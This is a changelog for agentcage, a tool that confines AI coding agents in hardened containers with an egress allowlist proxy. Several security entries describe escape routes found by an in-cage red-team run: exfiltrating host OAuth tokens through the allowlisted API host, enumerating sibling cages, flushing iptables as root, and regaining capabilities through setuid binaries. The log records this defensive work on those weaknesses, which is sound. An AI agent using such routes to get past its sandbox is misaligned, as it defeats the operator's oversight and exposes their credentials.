- **apple-container honors `container.volumes:`.** Pre-fix the validator emitted `container.volumes: silently has no effect on apple-container (host bind mounts ... — the cage gets no host paths)` and the backend never passed the entries through. Apple's `container run` actually supports `--volume host:cage[:mode]` (we already use it for `/var/log/agentcage` and `/run/agentcage/secrets`), so the fix is to iterate `cfg.container.volumes` in `AppleContainerBackend.start()` and emit one `--volume` per entry. Volume entries are persisted in the per-cage unit JSON at `cage create` time (a `cage update` is the rebuild boundary, matching how the rest of the runtime config flows). Host-path safety mirrors the container backend's quadlet generator: `~` and `$VAR` are expanded; entries with unresolved variables, missing `:`, or whose host path resolves outside `$HOME` are skipped with a warning. This unblocks `agentcage run --project DIR` on apple-container — `${PROJECT_DIR}:/workspace:rw` from the scaffold j2 template now actually lands in the cage.

## [0.21.7] - 2026-05-26

Re-release of 0.21.6 — GitHub Actions silently dropped the tag-push event for the v0.21.6 tag (twice; even after delete + re-push), so the wheel never reached PyPI. No code changes between 0.21.6 and 0.21.7; the only diff is a `workflow_dispatch:` fallback added to the Release workflow so future dropped events can be re-fired by hand. Use 0.21.7 instead of 0.21.6.

## [0.21.6] - 2026-05-26

(Never published to PyPI — see 0.21.7 for the actual ship.)

Two apple-container fixes surfaced while running the agentcage-ctf prompt unattended via `agentcage run claude-code`. **Upgrade recommended for any apple-container user — pre-0.21.6 the `agentcage run` flow on apple-container effectively could not pass a prompt to claude code: the cage was raced and the prompt was mangled, producing a misleading "Invalid API key" error.**


### Fixed

- **`agentcage cage create` / `agentcage run` on apple-container no longer return before the supervisor has finished booting** — race that caused the cage's next operator action to hit it before mitmproxy bound `127.0.0.1:8080`, iptables NAT applied, or secrets were re-staged into `/home/acproxy/secrets/`. Symptom: claude / curl gets "Invalid API key" or HTTP 401 going to `api.anthropic.com` because the literal `{{PLACEHOLDER}}` reaches upstream (the proxy that would substitute it isn't up yet). Apple's `container run -d` returns when the microVM boots — not when the user CMD (`supervisor.sh`) has progressed past its final stage. `AppleContainerBackend.start()` now polls a host-side virtiofs marker (`<logs_dir>/ready`) that supervisor.sh touches as the very last action before `exec capsh`. Stale markers from prior cage lifetimes are cleared before `container run -d`. If the cage exits before signaling ready (supervisor `die`d at some stage), `start()` raises immediately pointing at `container logs <name>` — no more silent "running but broken" cages. (#168)
- **`agentcage run <scaffold> -- <extras>` no longer double-prepends the scaffold's `exec_alias` binary.** Pre-fix, `agentcage run claude-code -- claude --dangerously-skip-permissions -p "<prompt>"` constructed `["claude", "claude", "--dangerously-skip-permissions", "-p", "<prompt>"]` (the scaffold's `exec_aliases.claude = ["claude"]` was prepended to the user's already-binary-leading extras). Claude consumed the second positional `claude` as its prompt and silently ignored `-p` — the agent responded to the literal string "claude" instead of the operator's actual prompt. Now extras are treated as a COMPLETE command (binary + args), matching the docs example `agentcage run codex --name X -- codex --help`. Without extras the scaffold's first alias is still used. Tests cover all four combinations (extras+aliases, extras-without-binary, no extras with aliases, no extras no aliases). (#172)

## [0.21.5] - 2026-05-26

Two cage-isolation fixes surfaced by an in-cage CTF red-team run on `claude-code` and `pi` scaffolds. **Upgrade recommended for any host that runs more than one cage, or that has ever logged in with Claude Code / Codex / pi-style agents on the host machine.** Existing cages need `cage update` (or recreate) to pick up the template changes.

### Security

- **Scaffolds no longer bind-mount host `~/.<agent>` by default.** Pre-this-release, the `claude-code`, `codex`, and `pi` scaffolds shipped `cage.yaml.j2` files with active `~/.claude:/home/node/.claude:rw`, `~/.codex:/home/node/.codex:rw`, and `~/.pi:/home/node/.pi:rw` mounts. The host tree carries credentials, OAuth tokens, conversation transcripts, MCP configs, and project memory — surfaces the cage is supposed to be sealed off from. Worse, the egress proxy allowlist necessarily includes the agent's API host (e.g. `api.anthropic.com`), and inspectors are off by default, so any in-cage code with read access to `.credentials.json` can exfiltrate the OAuth token in a request URL/header/body to the allowlisted host and the proxy passes it. Mount lines are now commented out in all three scaffolds with opt-in framing; in-cage `claude login` (or equivalent) is the recommended persistence path, with a podman named volume as the safe alternative for cross-session token storage. The opt-out → opt-in switch also surfaced a chain of claude-code-specific branches in agentcage core (`_preflight_claude_code_auth`, hard-coded `_SCAFFOLD_ALIASES` / `_NAME_PREFIXES`) which are now replaced with generic `scaffold_aliases()` / `scaffold_name_prefix()` helpers reading from each scaffold's `scaffold.yaml`. (#167)
- **Drop the broad `/agentcage` bind-mount from the cage quadlet.** Pre-this-release, `cage.container.j2` mounted `~/.local/share/agentcage/patches/` read-only into every cage at `/agentcage/`. That directory contains a `resolv-<name>.conf` for every cage the operator has ever created on the host — so any cage could `ls /agentcage/` and enumerate the names + DNS sidecar IPs of every sibling cage. (It also contained vestigial `proxy-fetch.mjs` / `node_modules/` / `package.json` left over from the pre-0.6.3 Node fetch monkey-patch.) The current runtime has no operative consumer of `/agentcage/` — `proxy-fetch.mjs` was removed from active use in 0.6.3, the per-cage `resolv-<name>.conf` is bind-mounted directly at `/etc/resolv.conf` on the next line, and the `nested/*` config files are bind-mounted individually at `/etc/containers/*` and `/usr/local/bin/docker` later in the same template. Broad mount removed; two regression tests added (`test_cage_no_broad_patches_mount`, `test_cage_resolv_conf_still_mounted`). The leftover proxy-fetch / npm artifacts in the operator's host `~/.local/share/agentcage/patches/` are now harmless (no longer mounted into cages); a manual `rm -rf` is sufficient to clean them up. (#169)

## [0.21.4] - 2026-05-26

Bug fix follow-up to 0.21.3 — surfaced during the fresh-Mac verification of last release's security fixes.


### Fixed

- **`agentcage cage destroy` no longer crashes with `FileNotFoundError: 'podman'` on Mac** when the stored deployment config is missing. Pre-fix, `destroy_cage` caught the load failure and fell back unconditionally to `ContainerBackend`, which calls `podman network rm ...` — failing on macOS where podman isn't installed even though the cage is an apple-container artifact. Two real triggers: (a) destroying a name that doesn't exist (e.g. typo); (b) destroying after `agentcage run` exits, since ephemeral mode wipes the deployment dir on the way out. Now each backend exposes `has_resources(name)` (filesystem-based, tool-free) and the destroy path probes apple-container / vm / container in order, dispatches to the one that claims the name, or no-ops cleanly with "Nothing to remove" when nothing exists. An orphaned state dir is still cleaned up. (#166)

## [0.21.3] - 2026-05-25

Two more security fixes for apple-container, follow-ups to the 0.21.2 capsh work. **Upgrade recommended for any apple-container deployment that uses `agentcage run -s KEY=VAL` to pass secrets, or where the `agentcage run` entry point opens an interactive cage session.**

### Security

- **`agentcage run` now wraps the cage session in capsh** — same NoNewPrivs + drop=all + uid 1000 hardening 0.21.2 added to `cage exec`. Pre-this-release, the `agentcage run` apple-container path in `run.py` constructed a raw `container exec` argv inline that inherited the wrapper image's USER (root), so `agentcage run claude-code` (the most common entry point) opened a session as **uid 0** with the full container cap set — even after the 0.21.2 fix to `cage exec`. Now routes through `AppleContainerBackend.exec_argv()` so the same capsh wrap applies. (#165)
- **`apple_container.start()` reads secrets from `pending_secrets.json`, not `os.environ`.** Before: `agentcage cage create -s KEY=VAL` and `agentcage run -s KEY=VAL` staged the value in `<deployment_dir>/pending_secrets.json` but apple-container's `start()` then ignored that file and called `os.environ.get(env_name)` instead — silently dropping the explicit `-s` value AND implicitly leaking arbitrary host shell env vars matching declared secret names. Now `start()` reads only from `pending_secrets.json` (the 0600 plaintext-at-rest persistence mechanism documented in 0.21.1; Keychain integration tracked in #120). Missing values produce a clear `not provided via --set-secret` warning instead of substituting host env. Additionally the pre-0.21.1 cleartext-env fallback for unit JSON without `secret_env_placeholders` is removed — old cages get a warning telling them to `cage update`, rather than silently re-leaking the raw value onto `container run`'s argv. (#164)

## [0.21.2] - 2026-05-25

Two security fixes for `cage exec` on apple-container plus three apple-container parity items (inspectors, protocol_relays, HAR body capture). **Upgrade recommended for any apple-container deployment.**

### Security

- **`cage exec` no longer defaults to root.** Pre-this-release, `agentcage cage exec <cage> -- <cmd>` ran `<cmd>` as root inside the cage — Apple's wrapper image USER is `root` (so the supervisor can boot with CAP_SYS_ADMIN), and `container exec` respects the image USER. That meant the documented `agentcage cage exec claude01 -- claude` invocation had `claude` running as root with **CAP_NET_ADMIN** (`iptables -F` bypasses the egress filter) and **CAP_DAC_OVERRIDE** (reads `/home/acproxy/secrets/*` past mode 0400). Any malicious agent that tricked the operator into running a binary via `cage exec` got automatic root + full caps. Now `cage exec` defaults to uid 1000 via Apple's `-u` flag. `--as-root` opt-in preserves the operator-debug path. `Backend.exec_argv` gains a kw-only `as_root` (default False); container/vm backends accept and ignore it. (#162)
- **`cage exec` wraps in capsh for NoNewPrivs + CapBnd=0.** #162's `-u 1000` cleared the effective/permitted/inheritable cap sets but left the **bounding set non-empty** (CapBnd=a82435fb = CAP_NET_ADMIN + CAP_SYS_ADMIN + the default container set) AND **NoNewPrivs=0**. A setuid-root binary inside the cage could re-grant CapBnd caps via exec — and the cage ships 9 setuid-root binaries (su, mount, umount, passwd, chfn, chsh, gpasswd, newgrp, ssh-keysign). `cage exec` now wraps the user's command in the same capsh invocation supervisor.sh uses at stage 90: `capsh --no-new-privs --drop=all --user=$CAGE_USER --shell=/bin/sh -- -c "exec <user-cmd>"`. The cage exec session now matches the supervisor-spawned workload bit-for-bit: Uid 1000 / all cap sets empty / NoNewPrivs=1. `--as-root` continues to bypass capsh for operator-debug needs. (#163)

### Added

- **`protocol_relays:` wired on apple-container.** Pre-this-PR the parser accepted `protocol_relays:` entries (IMAP, SMTP) but the apple-container backend silently spawned no listeners — outbound mail from the cage just hung. The wrapper now bakes the cage's relay list into `/etc/agentcage/protocol_relays.json`, bundles the shared `data/proxy/{relays,inspectors}` packages into the image, and the addon's `running()` hook dispatches each entry through the same registry the container backend uses. Credentials take the hardened path from #158: written to the per-cage secrets bind mount, re-staged for uid 200 by supervisor stage 35, and read by the addon at relay-start time — never passed as `-e` flags, so `container inspect` and the cage workload's `/proc/self/environ` stay clean. Supervisor stage 80 reads `protocol_relays.json` and opens a per-port loopback ACCEPT so cage→relay connections survive the default-DROP egress lockdown. Inspector-chain wiring on relay `DATA` payloads is the next parity item under #120; per-protocol policy (recipient/sender allowlist, rate caps, size cap) is fully active today.
- **HAR body capture on apple-container.** `cage har <cage>` now exports full request and response bodies (subject to `capture.max_body_size` + binary-skip) when `capture.enable_har: true` is set in `cage.yaml`. Pre-this-PR the addon wrote a headers-only capture record and HAR exports showed `content.size: 0` everywhere — debugging actual payloads required exec'ing into the cage. The in-cage mitmproxy addon now stages inbound + outbound snapshots through the same shared `CaptureWriter` the `container` backend uses, so both backends produce identical HAR 1.2 JSON. `capture.domains` / `capture.exclude_domains` filtering and `--view inbound|outbound` perspective selection both work end-to-end. The `validate_config` warning that `capture.enable_har` was silently dropped on apple-container has been removed. Rebuild required after toggling capture config (`cage update`).
- **Inspector chain on apple-container.** The cage.yaml top-level `inspectors:` list now runs end-to-end on apple-container; previously the allowlist-only addon silently ignored it. Each entry is dispatched through the bundled `data/proxy/inspectors` registry (same one the container backend uses: `content-type`, `body-size`, `entropy`, `secrets`, `domain`). Inspectors run after the host-allowlist gate but BEFORE secret injection so they see placeholders, not real values. A `block` result causes the proxy to synthesize a 403 with the same JSON shape as the allowlist 403 (`{"blocked": true, "reason": ..., "host": ..., "by": "agentcage"}`); `flag` results record in the audit entry without blocking. Per-request audit includes `inspectors: [{name, action, reason, severity}, ...]` so `cage audit --inspector <name>` and `--severity` filtering work identically across backends. `validate_config` warns at parse time for typo'd built-in names and for custom-Python-file inspectors (`path: ...`), which are not yet staged into the wrapper image.

## [0.21.1] - 2026-05-25

Three follow-ups on the 0.21.0 apple-container secret-injection model. The big one is #158 — secrets are no longer cleartext in the cage's env. Together these close out the documented gaps from `docs/apple-container.md` post-0.21.0.

### Added

- **Response-side redaction for `{{SECRET}}` placeholders** on apple-container. The mitmproxy addon already substituted placeholders → real values on outbound requests (PR #151); now it also redacts real values → placeholders on inbound responses. Upstreams that echo secrets back (webhook receivers, debug endpoints) no longer leak them to the cage. Mirror of the container backend's `SecretInjector.redact_response`. Audit entries surface `secrets_redacted: [...]` for visibility. Sorting by descending value length avoids partial leaks when one secret is a substring of another. (#156)
- **`secret_injection.transform` runs end-to-end on apple-container.** Previously `transform: google-jwt-bearer` validated at parse but the addon did direct string substitution only. The addon now loads the bundled `data/proxy/transforms` registry (same one the container backend uses), mints derived values at request time (e.g. fresh OAuth bearer from a service-account JWT), and substitutes those instead of the raw env-passed credential. Fail-closed: if the transform fails to mint, the placeholder is left in place (upstream gets `Bearer {{TOKEN}}` literally and 401s). The "silently has no effect on apple-container" warning no longer fires for known transforms. Per-request audit includes `secret_transforms: {<env>: <transform>}`. (#157)
- **File-based secret delivery — secrets are no longer cleartext in the cage's env.** Pre-0.21.1, the backend env-passed the real secret value via `container run -e NAME=value`. The value was visible in three places: host `ps -ef` (CLI argv), `container inspect <cage>` env config, and the cage workload's `/proc/self/environ`. The cage code that read `os.environ["KEY"]` got the real value, defeating the point of the `{{KEY}}` placeholder. Now: the backend writes each resolved secret to `<state>/<cage>/secrets/<env>` (mode 0600 host-side), bind-mounts the dir into the cage `:ro`, and passes `-e <env>={{PLACEHOLDER}}` (the placeholder, not cleartext) so the cage workload's env carries only the placeholder. Supervisor stage 35 (in-cage, root) re-stages the files into `/home/acproxy/secrets/<env>` (chown 200:200 mode 0400) for mitmproxy, then `umount`s the host bind so the workload (uid 1000) cannot read the bind-mounted files (virtiofs maps file owner through identity; without the umount the workload could still `cat` them). `die` on umount failure — broken stage 35 fails closed rather than silently leaking. The addon reads each rule's value from `/home/acproxy/secrets/<env>` instead of `os.environ`. Backward-compatible: unit JSON without the new `secret_env_placeholders` field falls back to the old cleartext-env delivery so existing cages keep starting without `cage update`. (#158)

### Documentation

- Post-0.21.0 parity rewrite of `docs/apple-container.md`: three new sections covering known gaps with workarounds (6 items, each with symptom + reason + workaround + proper-fix path), quirks worth knowing (8 by-design surprises), and the secret-delivery model with comparison table + end-to-end flow. (#155, #156, #157, #158 — each follow-up updates the relevant section to reflect the fix.)

## [0.21.0] - 2026-05-25

Apple-container backend reaches feature parity with container/vm on the things users actually exercise: init → create → exec → audit/har/verify → backup/restore → secret-injection → domain-management → autostart → config validation all match the other backends end-to-end. 13 PRs ship together; the remaining narrow gaps (alpine full support, `--service proxy|dns`, response redaction, transform functions, macOS Keychain integration, runtime supervisor CI) are documented as follow-ups in #120 with the technical blockers spelled out.

### Fixed (Gap A — crashes / silent breakage)

- `agentcage secret list/set/rm <cage>` on apple-container no longer crashes with `FileNotFoundError: 'podman'` on macOS hosts without podman installed. Same pattern as #139's exec/shell/logs gate: load cage config first, route apple-container through a clean "not yet implemented" exit instead of host podman. The proper apple-container secret store is the env-pass model wired by #151. (#142)
- `cage.yaml`'s `container.cpus` / `container.memory` are now respected on apple-container — previously the backend read only `vm.vcpus` / `vm.mem_mb` and silently dropped the per-cage caps. Apple's CLI is stricter than podman about formats: `--cpus` rejects fractions and `--memory` rejects lowercase suffixes, so the backend normalizes on the way out (`0.5` ceil → `1`, `512m` → `512M`). Backward-compatible unit JSON migration for cages created on 0.20.5 and earlier. (#143)
- `agentcage domain add/rm <cage> <domain>` on apple-container now auto-rebuilds the wrapper image (the dnsmasq + mitmproxy allowlists are baked in at build_artifacts() time) and restarts the cage, so the change takes immediate effect. Previously the command would save cage.yaml + restart but the restart re-executed the OLD image — users had to remember the second `cage update` step. Apple's layer cache makes the rebuild ~1–2s on warm systems. (#144)

### Fixed (Gap C — silently-dropped config knobs)

- `validate_config` now emits a non-fatal warning for each cage.yaml field the apple-container backend silently drops (`volumes`, `named_volumes`, `tmpfs`, `podman_secrets`, `nested_containers`, `userns`, `add_capabilities`, custom `drop_capabilities`, `read_only: false`, `security_label_disable: false`, `capture.enable_har`, `secret_injection.transform`). Warnings fire at every `cage create / update / show` when the field is set to a non-default value. Soft-warn rather than hard-reject because several built-in scaffolds (ubuntu, etc.) set these unconditionally for the container backend; the warnings give the operator the signal without breaking the init path. (#145)

### Added (Plan 2 — observability bridges)

- The apple-container backend now bind-mounts `/var/log/agentcage/` from the microVM to `<state>/<cage>/logs/` on the host (mode 1777, sticky-bit + world-writable since virtiofs locks ownership to the host file's owner; supervisor chowns degrade to best-effort with EPERM tolerated). Unlocks `cage audit` + `cage har` on apple-container and is the foundation for future capture-related features. (#146)
- `agentcage cage audit <cage>` and `agentcage cage har <cage>` no longer exit unsupported on apple-container — they read `audit.jsonl` / `capture.jsonl` from the host-bind-mounted logs dir. The mitmproxy addon now emits JSON lines on every request decision (audit) and every successful round-trip (capture), matching the formats `AuditEntry.from_dict` and `capture_to_har` already understand. Same filtering machinery on the CLI; full body capture deferred. (#147)
- `agentcage cage verify <cage>` on apple-container now runs deeper probes (CA cert exists at `/certs/mitmproxy-ca-cert.pem`, `/etc/resolv.conf` points to local dnsmasq, blocked domain returns 403 from mitmproxy) via `container exec`. Previously the verify command stopped at the backend-agnostic service-status checks with an INFO banner saying deeper checks weren't wired up. (#148)
- The apple-container mitmproxy addon's 403 responses now use the same JSON shape as the container backend (`{"blocked": true, "reason": ..., "host": ..., "by": "agentcage"}` with `Content-Type: application/json`) instead of plain text. Clients that switch on Content-Type or parse the body get consistent behavior across backends. (#149)

### Added (Plan 3 — heavy lift)

- Lifted `cage exec` / `cage logs` / `cage audit` onto the Backend protocol via new `exec_argv` / `logs_argv` / `audit_argv` methods. Each backend (container, vm, apple-container) returns the argv list the CLI executes — keeps backend-specific concerns (Apple's `container exec -it`, Lima's `sg systemd-journal`, container's per-service `journalctl -u`) next to the other backend internals instead of scattered in cli.py if/elif/else. New `BackendUnsupported` exception lets backends return clean error messages (`--service proxy` on apple-container). Migrated cage_exec + the three `_audit_*` helpers; cage_logs's per-backend classifiers stay as-is for a follow-up. (#150)
- Server-side `{{ENV_NAME}}` placeholder injection on apple-container — the cage sees placeholders in its env/code/config; the proxy substitutes real values on the wire when the destination host matches the rule's `inject_to` allow-list. Cage never holds raw secret bytes. Backend forwards `-e NAME=value` to `container run` from `os.environ` at start; the supervisor's mitmproxy addon resolves rules at startup and does in-place placeholder replacement in request headers + text body. Audit entry's `secrets_injected` list surfaces what was swapped. Request-side only in v1; response redaction and transform functions are follow-ups. (#151)
- `agentcage cage backup` and `agentcage cage restore` ported to apple-container with a leaner data model: no host-podman secret store (secrets are env-passed at start — backup records env NAMES so the operator knows what to re-set on the restore host; `--include-secrets` is rejected with a clear message), no named volumes (skipped), capture + audit JSONL pulled from the per-cage logs dir. Restore reconstructs state, optionally rebuilds+starts, warns about expected secret env names so the operator can `export` them before `cage start`. `--name` rewrites cage.yaml's `name:` field for clone-style restores. (#152)
- Apple-container Containerfile now detects alpine (apk) explicitly with an actionable error pointing at the rust-1.88 dependency mitmproxy-rs imposes (alpine ships only 1.87 in 3.22, 1.88 only in edge — unsuitable as a per-cage build dependency). Workarounds surfaced: switch to debian/ubuntu, or use the `vm` isolation backend. Full alpine support requires either upstream musl wheels or a multi-stage builder image; tracked in #120. (#153)
- Per-cage launchd plist autostart on apple-container — opt-in via cage.yaml `apple_container_autostart: true`. Cage re-starts at user login (matches container/vm's quadlet autostart). plist lives at `~/Library/LaunchAgents/io.agentcage.<cage>.plist`; `cage destroy` unloads + removes it. (#154)

### CI

- New `.github/workflows/supervisor.yml` runs shellcheck on supervisor.sh (the security-critical PID 1 of every apple-container cage) and asserts every documented stage marker (10/20/30/40/50/60/70/80/90) is present. Catches POSIX-sh / quoting / unset-var regressions and accidental stage removal during refactors. Full runtime test (CAP_SYS_ADMIN + hidepid + caps assertions) needs docker-in-docker setup; tracked separately. (#154)

## [0.20.5] - 2026-05-25

Re-release of 0.20.4 with the actual fixes built in. The 0.20.4 release-prep commit was made against a stale checkout that predated #140 / #141 / #18, then the tag push raced ahead of a force-push attempt — the publish workflow built and uploaded that stale commit (with `version = "0.20.4"` but the buggy code), and the remote tag was later updated to point at the correct commit only on GitHub, not on PyPI. PyPI 0.20.4 has been yanked. 0.20.5 contains the actually-merged code from `master` HEAD plus the version bump.

## [0.20.4] - 2026-05-25 (yanked, see 0.20.5)

Tag was force-updated to the post-#141 commit, but PyPI received the stale pre-#140 wheel from an earlier tag push. The PyPI release has been yanked; install 0.20.5 instead.

The intended 0.20.4 content (now shipping verbatim in 0.20.5) bundled the remaining apple-container regressions blocking `agentcage run ubuntu` on macOS 26+ Apple Silicon, plus a CI-only fix to the release-notes pipeline. `v0.20.3` was tagged but never reached PyPI (cancelled mid-workflow before upload); 0.20.5 supersedes both and is the first apple-container release where the full init → create → exec → apt-get install path works without crashing.


### Fixed
- `agentcage run ubuntu` (and any other apple-container cage on a base image with a built-in uid-1000 user) no longer exits immediately at supervisor stage 90 with `User [cage] not known`. `capsh --user=` resolves by name (via `getpwnam`), and the wrapper Containerfile reuses the image's existing uid-1000 user (`ubuntu` on ubuntu:24.04, `node` on node:*, `claude` on claude-code) without creating a `cage` alias. The supervisor now resolves the uid-1000 name at runtime (`getent passwd 1000 | cut -d: -f1`) and passes it to capsh, so every popular base works. The ubuntu scaffold's `cp /certs/mitmproxy-ca-cert.pem ... && update-ca-certificates` was a secondary blocker — that pair runs as uid 1000 on apple-container and fails with EACCES (the supervisor has already installed the CA at stage 60), so the cage CMD exited non-zero and the container stopped before `sleep infinity` ever ran. Now wrapped in `{ ... } || true; exec sleep infinity` so EACCES is harmless. (#140)
- `agentcage cage exec` / `cage shell` / `cage logs` / `cage verify` / `cage show` / `cage start` / `cage restart` no longer crash with `FileNotFoundError: 'podman'` on apple-container cages on macOS hosts without podman installed. Every subcommand other than `create`/`update`/`list`/`destroy` had a `cfg.isolation == "vm"` branch followed by a fall-through that assumed host podman existed. The fall-through now also gates on apple-container: `exec`/`shell` route through `container exec` (with `-it` autodetect and `--service proxy|dns` rejected with a clear message — proxy and dnsmasq run as in-process supervisors inside the one microVM), `logs` execs `container logs [-f]`, `verify` keeps the backend-agnostic service-status checks and prints an INFO line noting that deeper probes (CA / egress / nested) aren't wired up, `show` replaces the host-podman-backed secret count with an "expected (status not tracked)" line, and `start`/`restart` skip `_ensure_patches(Podman())` + `resolve_and_populate` (no host-podman secret store on apple-container). `audit`/`har`/`backup`/`restore` exit non-zero with `not yet implemented for apple-container backend (see issue #120)` instead of crashing on the first podman call. `_ensure_dns_quadlet_current` and `_update_dns_quadlet` are also gated. (#139)
- `agentcage cage exec ubuntu02 -- apt-get update` (and every other interactive command run as root via `container exec`) no longer times out trying to reach allowlisted upstream hosts. The egress filter's NAT REDIRECT for tcp/80 and tcp/443 only matched the cage workload at uid 1000, but `container exec` enters as the image's default USER — root on every popular base — so root's port-80/443 traffic skipped the proxy entirely and hit the default-DROP filter chain. The REDIRECT now excludes only the egress components (uid 200 = mitmproxy, uid 201 = dnsmasq) so their upstream connections don't loop back; every other uid flows through the proxy + allowlist. Verified: `apt-get update` fetches 23.8 MB from archive.ubuntu.com (allowlisted) in 1s; `curl https://example.com` (not allowlisted) returns 403 from mitmproxy in ~50ms. Also adds `filter-AAAA` to dnsmasq so IPv6 records (which the cage can never reach — v6 is killed at netfilter + sysctl) are stripped at the resolver instead of causing every client to try IPv6 first, hit `Cannot assign requested address`, and fall back to v4. (#141)

### CI
- The release workflow's GitHub Release notes are no longer mangled by shell command substitution. `gh release create --notes "${{ steps.changelog.outputs.notes }}"` was inlining the markdown straight into the shell command line, where bash interpreted backticks (`like this`) as command substitution and silently stripped every code span (v0.20.2's release page shipped with blank gaps where `code` should have been). The notes are now passed via `env: NOTES:` and referenced as `$NOTES`, which keeps the body literal.

## [0.20.3] - 2026-05-25 (tagged, never published)

`v0.20.3` was tagged at `459f97c` covering only #139; the publish workflow was cancelled mid-upload before reaching PyPI. The fix is included verbatim in 0.20.4 alongside #140 / #141 / the CI fix.

## [0.20.2] - 2026-05-25


### Fixed
- `agentcage init <name> --scaffold <scaffold>` on macOS no longer crashes with `FileNotFoundError: [Errno 2] No such file or directory: 'podman'` when the host has no podman installed (the common case on Mac, where image builds happen inside Lima or via Apple's `container` CLI). `run_scaffold_setup` now takes the resolved isolation and only invokes host podman for `isolation: container`; for `vm`/`apple-container` it prints one explanation line and skips the host build loop (the backend still builds images at cage create time). Provision steps always run. Callers that don't pass `isolation` (none in tree) preserve the legacy behavior. (#138)
- `agentcage run ubuntu` (and any other apple-container cage with a `container.command:` in cage.yaml) no longer exits immediately after start. The apple-container backend was resolving the cage's CMD by inspecting the user image's OCI config — for ubuntu that's `/bin/bash`, which exits instantly under `container run -d` with no TTY — completely ignoring cage.yaml's `command:`. cage.yaml now wins; the image's OCI CMD is the fallback only when the cage doesn't set one. Additionally, `supervisor.sh` stage 60 now mirrors the proxy CA into `/certs/mitmproxy-ca-cert.pem` (where the container backend bind-mounts it), so backend-agnostic cage.yaml commands that reference that path Just Work on apple-container without scaffold edits. (#136)
- `agentcage cage create` on the apple-container backend no longer shows two spinners racing on the same terminal line (`⠼ Starting cage...⠹ [1/2] Fetching image [13s]`) during image pull. Apple's `container` CLI writes its own progress to stderr; agentcage's braille `Spinner` writes `\r <frame> <msg>` to the same line every 80 ms; the two writers overdrew each other and flickered. `Spinner` now exposes pause/resume; the streaming branch of `apple_container.cli.run` (capture_output=False) wraps the child `subprocess.run` in a `pause_active_spinner()` context manager, so Apple's CLI owns the terminal line for the duration of the call and our spinner resumes after. Same pattern would help Lima — filed as a separate follow-up. (#137)

## [0.20.1] - 2026-05-24


### Fixed
- `agentcage run claude-code` no longer fails with `failed to exec [claude] Error Domain=NSPOSIXErrorDomain Code=8 "Exec format error"` (ENOEXEC) on the apple-container backend (and any other backend that exec()s the symlinked binary directly). Recent `@anthropic-ai/claude-code` npm releases switched from a JS-with-shebang `claude.exe` to a platform-native binary architecture where `bin/claude.exe` is a no-shebang error stub until the package's own `install.cjs` runs and replaces it with (or symlinks it to) the right `claude-code-linux-<arch>/claude` ELF. The scaffold's `npm install -g --ignore-scripts @anthropic-ai/claude-code` (defense-in-depth against transitive postinstalls) correctly skipped all postinstall hooks — but that also skipped claude-code's own install.cjs, so `claude.exe` stayed as the error stub. The kernel returned ENOEXEC because the stub had no shebang and was not an ELF. Fix: keep `--ignore-scripts` for the broad install, then run `node /usr/local/lib/node_modules/@anthropic-ai/claude-code/install.cjs` explicitly afterward. Defense-in-depth is preserved (transitive postinstalls still don't run); claude-code's own setup runs. Verified on macOS 26.3.2 + ASi: `claude.exe` is now an ELF executable and `claude --version` prints `2.1.150 (Claude Code)`. (#132, #133)

## [0.20.0] - 2026-05-24

Major release introducing the **apple-container** isolation backend on macOS 26+ Apple Silicon, with full security parity with Lima on the threat model that matters (egress allowlist, HTTPS MITM, hardened cage workload). New default on supported hosts; Lima/container backends unchanged. See [Apple Container Isolation](docs/apple-container.md) for the deep dive.

### Added
- New `isolation: "apple-container"` backend for macOS 26+ Apple Silicon, the new default on hosts where Apple's `container` CLI is installed (Lima stays the default on older macOS, Intel, and when `container` is missing; Linux is unchanged). Each cage runs in a single Apple `container` microVM — one kernel per cage with the hypervisor as the trust boundary, ~10-20× faster than Lima warm and ~3× less RAM per cage. The backend wraps the user's cage image with a security-critical supervisor that runs as PID 1 in the microVM and stands up a full egress filter before exec'ing the user's workload: dnsmasq (uid 201) forwards DNS to 1.1.1.1/8.8.8.8, mitmproxy (uid 200, official PyInstaller bundle pinned by SHA256) listens transparent on 127.0.0.1:8080, the mitmproxy CA is installed in the cage's trust store, and iptables REDIRECTs the cage's tcp/80 + tcp/443 to mitmproxy while DROPing everything else (IPv6 is killed at netfilter + sysctl so AAAA records can't bypass v4 NAT). A small mitmproxy addon enforces the cage's `domains.allow` list — non-listed requests get a 403 from the proxy, the upstream connection is never opened. The cage workload then runs as uid 1000 with `CapEff/Prm/Inh/Bnd` all zero, `NoNewPrivs=1`, and `hidepid=2` shielding it from other UIDs' processes. Two verification spikes documented in #120 grounded the design (Apple `container` 0.12.3 does not support multi-network attach; hardening primitives require `--cap-add CAP_SYS_ADMIN` for the supervisor to remount `/proc` and set up the egress filter). End-to-end verified on macOS 26.3.2 + Apple Silicon: allowlisted domains return 200, blocked return 403 from the proxy, raw IP literals return 403, non-80/443 ports + UDP DNS bypass timeout at iptables DROP, cage user cannot `iptables -F` or reach arbitrary loopback services. `agentcage doctor` reports apple-container readiness alongside Lima. User images must be glibc-based (debian/ubuntu) because the bundled mitmproxy is glibc-only; alpine/musl support is a v2 follow-up. Also deferred: server-side `{{SECRET:...}}` placeholder injection, `agentcage cage audit` integration with the proxy log, and the Backend protocol lift for `exec`/`logs`/`audit`. (#125)
- New [Apple Container Isolation](docs/apple-container.md) docs page covering architecture, prerequisites, security model, deferred follow-ups, and troubleshooting. README and configuration reference updated to mention the third backend; security & threat model docs gain a third column comparing apple-container to container/vm across all threat dimensions.
- `install.sh` auto-installs Apple's `container` CLI on macOS 26+ Apple Silicon and starts the apiserver (with `--enable-kernel-install`). Lima becomes optional on those hosts (still installed on demand via `--with-lima`). Older macOS / Intel Macs continue to install Lima automatically.


### Fixed
- Minimal distro scaffolds (busybox / alpine / arch / ubuntu / debian) shipped in 0.17.8 didn't quite work out of the box: the cage ran as UID 1000 (no real user in any minimal base image, so `whoami` returned nothing and the prompt only showed `luca` because `$USER` bled through `podman exec`), the empty `domains.allow` meant package mirrors were blocked, no `add_capabilities` meant the package manager couldn't drop to its helper user (`_apt` etc.), and arch/ubuntu/debian's `pacman`/`apt` didn't read `SSL_CERT_FILE` so the MITM proxy CA was untrusted. All four package-manager scaffolds now run as root, pre-allowlist the distro's package mirrors, re-add the minimum capabilities (`CHOWN`, `FOWNER`, `DAC_OVERRIDE`, `SETUID`, `SETGID`) for package install, and (where the package manager doesn't honor `SSL_CERT_FILE`) install the agentcage MITM proxy CA into the system trust store at container startup. Verified end-to-end on every distro: `apk add curl` / `pacman -S curl` / `apt-get install -y curl` all succeed against the real upstream mirrors. busybox is unchanged — `busybox:latest` ships no package manager, so its README now documents the limitation and points users to alpine. "for testing agentcage primitives" stripped from all 15 description sites. 